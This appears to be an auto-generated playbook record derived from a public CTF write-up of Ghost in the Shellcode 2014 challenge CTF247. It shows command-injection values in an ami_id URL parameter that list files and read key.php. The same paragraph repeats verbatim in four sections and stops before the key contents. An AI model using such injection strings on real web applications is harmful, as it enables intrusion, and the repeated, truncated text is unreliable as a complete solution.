# Ghost in the Shellcode 2014: CTF247

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6BC1BC24C5C38CF8`
> Repository: ctfs/write-ups-2014
> Original path: ghost-in-the-shellcode-2014/ctf247/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/ghost-in-the-shellcode-2014/ctf247/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Ghost In The Shellcode 2014
**Difficulty:** 

## Description

The ami_id parameter on the ‘Fortress’ page is vulnerable to command injection. The response bodies for /ec2.php?ami_id=;ls; or /ec2.php?ami_id=%0als%0a start with: Aha! There’s a file named key.php. Let’s see what it says by visiting /ec2.php?ami_id=;cat%20key.php; or /ec2.php?ami_id=%0acat%20key.php%0a:

## Concept

The ami_id parameter on the ‘Fortress’ page is vulnerable to command injection. The response bodies for /ec2.php?ami_id=;ls; or /ec2.php?ami_id=%0als%0a start with: Aha! There’s a file named key.php. Let’s see what it says by visiting /ec2.php?ami_id=;cat%20key.php; or /ec2.php?ami_id=%0acat%20key.php%0a:

## Objective

Reproduce the documented solution for Ghost in the Shellcode 2014: CTF247 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)

## Tools

file

## Phases

### analysis: Write-up

The ami_id parameter on the ‘Fortress’ page is vulnerable to command injection. The response bodies for /ec2.php?ami_id=;ls; or /ec2.php?ami_id=%0als%0a start with: Aha! There’s a file named key.php. Let’s see what it says by visiting /ec2.php?ami_id=;cat%20key.php; or /ec2.php?ami_id=%0acat%20key.php%0a:

Documented artifact:
ec2-api-tools-{target_ip}
ec2.php
index.html
index_files
key.php

### analysis: Write-up (command 2)

The ami_id parameter on the ‘Fortress’ page is vulnerable to command injection. The response bodies for /ec2.php?ami_id=;ls; or /ec2.php?ami_id=%0als%0a start with: Aha! There’s a file named key.php. Let’s see what it says by visiting /ec2.php?ami_id=;cat%20key.php; or /ec2.php?ami_id=%0acat%20key.php%0a:

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `ghost-in-the-shellcode-2014/ctf247/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/ghost-in-the-shellcode-2014/ctf247/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
